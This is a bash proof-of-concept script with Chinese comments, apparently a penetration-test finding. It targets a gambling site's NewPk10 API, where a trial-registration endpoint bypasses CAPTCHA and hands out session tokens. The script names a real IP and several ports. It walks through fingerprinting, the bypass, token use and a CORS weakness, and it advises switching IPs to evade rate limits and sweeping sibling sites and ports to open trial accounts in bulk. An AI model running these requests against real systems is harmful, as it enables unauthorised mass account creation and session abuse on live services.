# 6768娱乐 NewPk10 试玩注册接口 UserRegisterTest 绕过人机验证
# 前置：目标暴露 https://<HOST>/NewPk10/Api.Aspx 单入口 API；匿名；无需 Cookie/账号
# 依赖：curl（-k 容忍自签证书）；原始验证靶标 https://103.240.143.26:8126

HOST="${1:-https://<HOST>:<PORT>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
REF="$HOST/NewPk10/"
SLP=3

echo "=== [0] 指纹：确认是 NewPk10 单入口 API ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST/NewPk10/Api.Aspx?ac=GetWebConfig" -o /dev/null -w 'HTTP %{http_code}  len %{size_download}\n'
sleep $SLP

echo "=== [1] 阴性对照：正常注册被人机验证拦截 ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST/NewPk10/Api.Aspx?ac=UserRegister&UserName=zwtest&Pass=<REDACTED>"
echo
sleep $SLP

echo "=== [2] 阴性对照：发短信验证码同样被拦 ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST/NewPk10/Api.Aspx?ac=GetPhoneVerify&Phone=13800138000"
echo
sleep $SLP

echo "=== [3] 阴性对照：登录同样被拦 ==="
curl -k -s -A "$UA" -H "Referer: $REF" -X POST -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'UserName=test&Pass=<REDACTED>' "$HOST/NewPk10/Api.Aspx?ac=UserLogin"
echo
sleep $SLP

echo "=== [4] 绕过：试玩注册接口，仅凭 pass 开号并签发 Cid ==="
PASS="Test$(date +%s)"
RESP=$(curl -k -s -A "$UA" -H "Referer: $REF" "$HOST/NewPk10/Api.Aspx?ac=UserRegisterTest&pass=$PASS")
echo "$RESP"
# 期望：{"Status":0,"LoginName":"Guset_<uid>","LoginPass":"<pass>","UserId":<uid>,"Cid":"<token>","Message":"恭喜您，注册成功!"}
CID=$(echo "$RESP" | sed -n 's/.*"Cid":"\([^"]*\)".*/\1/p')
echo "Cid = $CID"
sleep $SLP

echo "=== [5] 验令牌：Cid 走 query 才能进登录态 ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST/NewPk10/Api.Aspx?ac=GetUserInfo&Cid=$CID"
echo
sleep $SLP

echo "=== [6] 反证：Cid 放 Cookie 无效，回落游客 ==="
curl -k -s -A "$UA" -H "Referer: $REF" -H "Cookie: Cid=$CID" "$HOST/NewPk10/Api.Aspx?ac=GetUserInfo"
echo

echo "=== [7] CORS 头（ACAO:* + ACAC:true）==="
curl -k -s -A "$UA" -D - -o /dev/null "$HOST/NewPk10/Api.Aspx?ac=GetWebConfig" | grep -i 'access-control'

# <REDACTED>========= 复现要点 / 判据 <REDACTED>=========
# 判成立（三条同时满足）：
#   a. UserRegister / GetPhoneVerify / UserLogin 均返回 {"Status":5,"Message":"请先完成人机验证!"}
#   b. UserRegisterTest&pass=xxx 返回 Status:0 且带 Cid
#   c. 用该 Cid 调 GetUserInfo 能拿回同一 UserId 的完整资料（Balance 等）
# 失败常见原因：
#   - Status:5「请先完成人机验证!」→ 该试玩分支已被修复/挂上验证码，本条不成立
#   - Status:1「您的操作过于频繁」→ 单 IP 节流命中，换出口 IP 或等窗口再试，不是失效
#   - Cid 拿回 UserId:0 → 令牌无效或已过期；确认 Cid 是用 query 传的，不是 Cookie
#   - 400/404/整页 HTML → action 名不对或 target 不是这套 NewPk10 前端，先跑 [0] 指纹
# 附带面：
#   - 响应体回显明文密码 LoginPass + Cid（16位）+ UserId 自增 ⇒ 用户总量可推算
#   - Cid 仅 URL query 传递 ⇒ 易被 Referer / 访问日志 / 代理日志抓取
#   - API 全站 CORS access-control-allow-origin:* 且 allow-credentials:true ⇒ 任意站点可跨域带令牌读数据
#
# 同类站迁移：action 名大小写不敏感（ac=userregistertest 亦可试）；同一族前端多挂
# /vn/、/xy/、/NewPk10/ 等子路径，逐个换前缀跑 [4] 即可。

# <REDACTED>========= 同族实例追加验证（2026-11-08，task#2 finding_id=20）<REDACTED>=========
# 同一 IP 其它端口同样成立，同一套 NewPk10 模板、同一入口 /NewPk10/Api.Aspx：
#   :8166「9B娱乐」  GET ?ac=UserRegisterTest&pass=Tst738935
#       → {"Status":0,"LoginName":"Guset_815005","UserId":815005,"Cid":"<REDACTED>","Message":"恭喜您，注册成功!"}
#   :8175「2028娱乐」 GET ?ac=UserRegisterTest&pass=<任意>
#       → {"Status":0,"UserId":904111,"Cid":"<REDACTED>"}
#   两站对照：ac=UserRegister / ac=GetPhoneVerify / ac=UserLogin 均返回 {"Status":5,"Message":"请先完成人机验证!"}
# 结论：验证码只挂在正式注册/登录/短信分支，试玩注册分支漏挂，是模板级缺陷；
#       对同一 IP 的端口段逐个跑 [4] 即可零凭据批量开出 Category4 / Balance2000 试玩号。